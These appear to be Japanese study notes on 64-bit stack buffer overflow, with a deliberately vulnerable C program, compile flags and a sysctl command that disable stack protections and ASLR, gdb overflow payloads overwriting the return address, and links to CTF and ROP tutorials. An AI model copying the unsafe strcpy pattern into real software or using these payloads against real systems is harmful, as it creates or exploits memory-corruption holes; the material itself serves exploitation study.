
# 初級
[The purpose of this paper is to learn the basics of 64 bits buffer overflow.](https://dl.packetstormsecurity.net/papers/attack/64bit-overflow.pdf)

<details><summary>【準備】 gdb-pedaインストール</summary><div>

[longld/peda: PEDA - Python Exploit Development Assistance for GDB](https://github.com/longld/peda)

```Shell
git clone https://github.com/longld/peda.git ~/peda
echo "source ~/peda/peda.py" >> ~/.gdbinit
echo "DONE! debug your program with gdb and enjoy"
```
</div></details>

<details><summary>【準備】 ｃソースファイル作成</summary><div>

```C
tee ~/bof.c <<EOF >/dev/null
#include <stdio.h>
#include <string.h>
#include <stdlib.h>
int main(int argc, char **argv) {
    char buffer[256];
    if(argc != 2) {
        exit(0);
    }
    printf("%p\n", buffer);
    strcpy(buffer, argv[1]);
    printf("%s\n", buffer);
    return 0;
}
EOF

```
</div></details>

<details><summary>【手順】 コピペ用</summary><div>

```
gcc -m64 bof.c -o bof -z execstack -fno-stack-protector

sudo sysctl -w kernel.randomize_va_space=0

run $(python -c 'print("A" * 300)')
run $(python -c 'print("A" * 264 + "\x7f\xff\xff\xff\xdc\x90"[::-1])')
run $(python -c 'print("A" * 264)')
x/20xg $rsp
0x7fffffffe190: 0x00007fffffffe388      0x00000002ffffe2e0

7f ff ff ff e3 88
```
</div></details>


# 中級
[namdicul's blog 2018 SECCON CTFで出題された「classic pwn」のwriteup](http://tomonori4565.hatenablog.com/entry/2018/11/12/152738)


[ももいろテクノロジー x64でスタックバッファオーバーフローをやってみる](http://inaz2.hatenablog.com/entry/2014/07/04/001851)

# その他
## 参考資料

### スタックのイメージ
[CTFで学ぶ脆弱性（スタックバッファオーバーフロー編・その1） | NTTデータ先端技術株式会社](http://www.intellilink.co.jp/article/column/ctf01.html)

[ASLRがあっても出来るreturn-to-libc攻撃 | 月と燃素と、ひと匙の砂糖](https://7io.org/2010/07/04/17:30:00/)

### GDB使い方
[GDB マニュアル](http://www.asahi-net.or.jp/~wg5k-ickw/html/online/gdb-4.18/gdb_toc.html)

[gdbの使い方のメモ - ももいろテクノロジー](http://inaz2.hatenablog.com/entry/2014/05/03/044943)

[Linux Interactive Exploit Development
with GDB and PEDA](http://ropshell.com/peda/Linux_Interactive_Exploit_Development_with_GDB_and_PEDA_Slides.pdf)

[簡単なプログラムをgdb-pedaで解析する - Szarny.io](http://szarny.hatenablog.com/entry/2017/08/27/174011)

[gdb-peda 使い方 コマンド一覧 - miyagawNote](http://ta1se1.hatenablog.com/entry/gdb/peda/command)

[バッファオーバーフローを実験する(deadbeefとeip奪取) - Szarny.io](http://szarny.hatenablog.com/entry/2017/08/29/050246)

### radare2

[Radare2 はじめの一歩 - trident-shield’s blog](https://trident-shield.hatenablog.com/entry/2018/10/21/010130)

### x64アセンブリ
[x64 アセンブリ 入門 - ゾンビ狩りクラブ](http://www.zombie-hunting-club.com/entry/2017/10/22/010630#leave)

### 様々な攻撃手法
[Return-Oriented Programmingで64ビットLinuxを攻撃する手法 | POSTD](https://postd.cc/64-bit-linux-return-oriented-programming/)
